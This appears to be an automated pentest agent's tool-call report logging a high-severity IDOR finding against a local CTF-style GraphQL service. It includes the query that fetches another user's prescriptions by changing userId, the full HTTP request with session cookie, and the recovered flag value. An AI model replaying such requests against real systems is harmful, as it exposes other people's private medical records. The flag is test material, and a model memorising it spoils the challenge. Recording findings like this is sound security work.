# Tool Call Report: cybersecurity-risk

## Basic Info

- **Tool**: cybersecurity-risk
- **Task**: 1-4
- **Call ID**: 3Icgdh3v80h3cWnGM88RNzlcbis

## Parameters

Parameter generation took **7.02s**

### Raw AI Response

``````````
```json
{
  "@action": "call-tool",
  "tool": "cybersecurity-risk",
  "params": {
    "target": "http://127.0.0.1:5003/graphql",
    "title": "GraphQL getPrescriptions 接口存在 IDOR 水平越权 / GraphQL IDOR Broken Access Control",
    "type": "auth-bypass",
    "severity": "high",
    "summary": "POST /graphql 的 getPrescriptions(userId:) 查询接受客户端传入的 userId 参数，服务端未校验当前 Session 用户与目标 userId 的归属关系。攻击者使用 user/user 凭据（userID=2）登录后，篡改 GraphQL 查询中的 userId 为 1（管理员），即可获取管理员全部 89 条处方数据，其中处方 id=43 的 flag 字段泄露了 flag{35e71c8c-88aa-427c-affe-d1dbd5cdbda9}。该缺陷属于典型的对象级授权失效（OWASP A01 Broken Access Control），任何已认证用户均可越权访问任意其他用户的处方数据。",
    "parameter": "userId (GraphQL query variable)",
    "payload": "query { getPrescriptions(userId: 1) { id userId prescriptionDetails flag } }",
    "response-file": "/home/djx/yakit-projects/temp/http-response-319040072.txt"
  }
}
```

<|TOOL_PARAM_request_7K6Cf|>
POST /graphql HTTP/1.1
Host: 127.0.0.1:5003
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Type: application/json
Cookie: session=.eJwlzjkOwkAMAMC_bE2xh7325jORT0GbkArxdyLRTzGfsucR57Ns7-OKR9lfXraiabwYzT0kcQ1qYkxmLWYiEoEDTQ7rrtA75qhLuIUoQL1Ft-oBTXMimEqwV-BKgYgLMym8p3vmEB9MCKwC4nyjubCG1nJHrjOO_6aX7w87xzB9.apPD7g.U0sVLaVXsFhTS8XjKpvbX-O5q2k
Content-Length: 88

{"query":"query { getPrescriptions(userId: 1) { id userId prescriptionDetails flag } }"}
<|TOOL_PARAM_request_END_7K6Cf|>
``````````

### Parsed Parameters (YAML)

``````````yaml
parameter: userId (GraphQL query variable)
payload: 'query { getPrescriptions(userId: 1) { id userId prescriptionDetails flag } }'
request: |-
    POST /graphql HTTP/1.1
    Host: 127.0.0.1:5003
    User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
    Content-Type: application/json
    Cookie: session=.eJwlzjkOwkAMAMC_bE2xh7325jORT0GbkArxdyLRTzGfsucR57Ns7-OKR9lfXraiabwYzT0kcQ1qYkxmLWYiEoEDTQ7rrtA75qhLuIUoQL1Ft-oBTXMimEqwV-BKgYgLMym8p3vmEB9MCKwC4nyjubCG1nJHrjOO_6aX7w87xzB9.apPD7g.U0sVLaVXsFhTS8XjKpvbX-O5q2k
    Content-Length: 88

    {"query":"query { getPrescriptions(userId: 1) { id userId prescriptionDetails flag } }"}
response-file: /home/djx/yakit-projects/temp/http-response-319040072.txt
severity: high
summary: POST /graphql 的 getPrescriptions(userId:) 查询接受客户端传入的 userId 参数，服务端未校验当前 Session 用户与目标 userId 的归属关系。攻击者使用 user/user 凭据（userID=2）登录后，篡改 GraphQL 查询中的 userId 为 1（管理员），即可获取管理员全部 89 条处方数据，其中处方 id=43 的 flag 字段泄露了 flag{35e71c8c-88aa-427c-affe-d1dbd5cdbda9}。该缺陷属于典型的对象级授权失效（OWASP A01 Broken Access Control），任何已认证用户均可越权访问任意其他用户的处方数据。
target: http://127.0.0.1:5003/graphql
title: GraphQL getPrescriptions 接口存在 IDOR 水平越权 / GraphQL IDOR Broken Access Control
type: auth-bypass
``````````

## Execution Result

(empty)

## STDOUT

``````````
[risk][HIGH] GraphQL IDOR Broken Access Control | URL: http://127.0.0.1:5003/graphql | Type: auth-bypass
``````````

## STDERR

(empty)
